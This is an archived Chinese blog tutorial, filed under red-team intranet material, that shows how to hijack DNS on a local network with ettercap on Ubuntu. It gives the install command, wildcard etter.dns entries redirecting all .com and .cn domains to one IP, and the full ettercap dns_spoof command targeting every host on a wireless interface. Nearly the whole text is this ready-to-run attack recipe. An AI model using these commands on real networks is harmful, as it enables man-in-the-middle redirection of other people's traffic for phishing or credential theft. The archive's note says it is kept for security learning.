---
title: Ubuntu下ettercap进行DNS内网DNS劫持
author: Tuuu Nya
blog_name: Tuuu Nya's blog
blog_url: http://www.hackersb.cn/
source_url: http://www.hackersb.cn/hacker/45.html
published_at: '2015-10-16'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- hexo
- hexo-theme
- hexo-blog
- Ubuntu
- ettercap
- 内网劫持
- 内网嗅探
summary: Security researcher
license: 版权归原作者所有
content_hash: sha256:9b2b109deb2b3502b5f9f6cc70f6af52a5262979e479d1253415d2d4c202b1d9
---

> **原文标题**：Ubuntu下ettercap进行DNS内网DNS劫持
> **作者 / 博客**：Tuuu Nya（[Tuuu Nya's blog](http://www.hackersb.cn/)）
> **原文链接**：<http://www.hackersb.cn/hacker/45.html>
> **发布日期**：2015-10-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x01 安装ettercap

ctrl+alt+T打开命令行，输入：

```
sudo apt-get install ettercap
```

## 0x02 修改配置文件

```
sudo vim /etc/ettercap/etter.dns
```

在最后一行加入：

```
*.com A 192.168.1.1
*.cn A 192.168.1.1
```

IP地址是要把IP解析到的IP

## 0x03 开始DNS劫持

```
ettercap -T -i wlan0 -q -P dns_spoof /// ///
```

-T文本模式 -i接要欺骗的适配器 -q安静模式 -P dns_spoof调用这个插件 /// ///代表所有IP和子网掩码（其他文章中写的是// 但是我测试//不成功 发现/// 三条斜杠就可以劫持了.. 各位自行测试啦。）

## 0x04 停止DNS劫持

```
CTRL+C
```
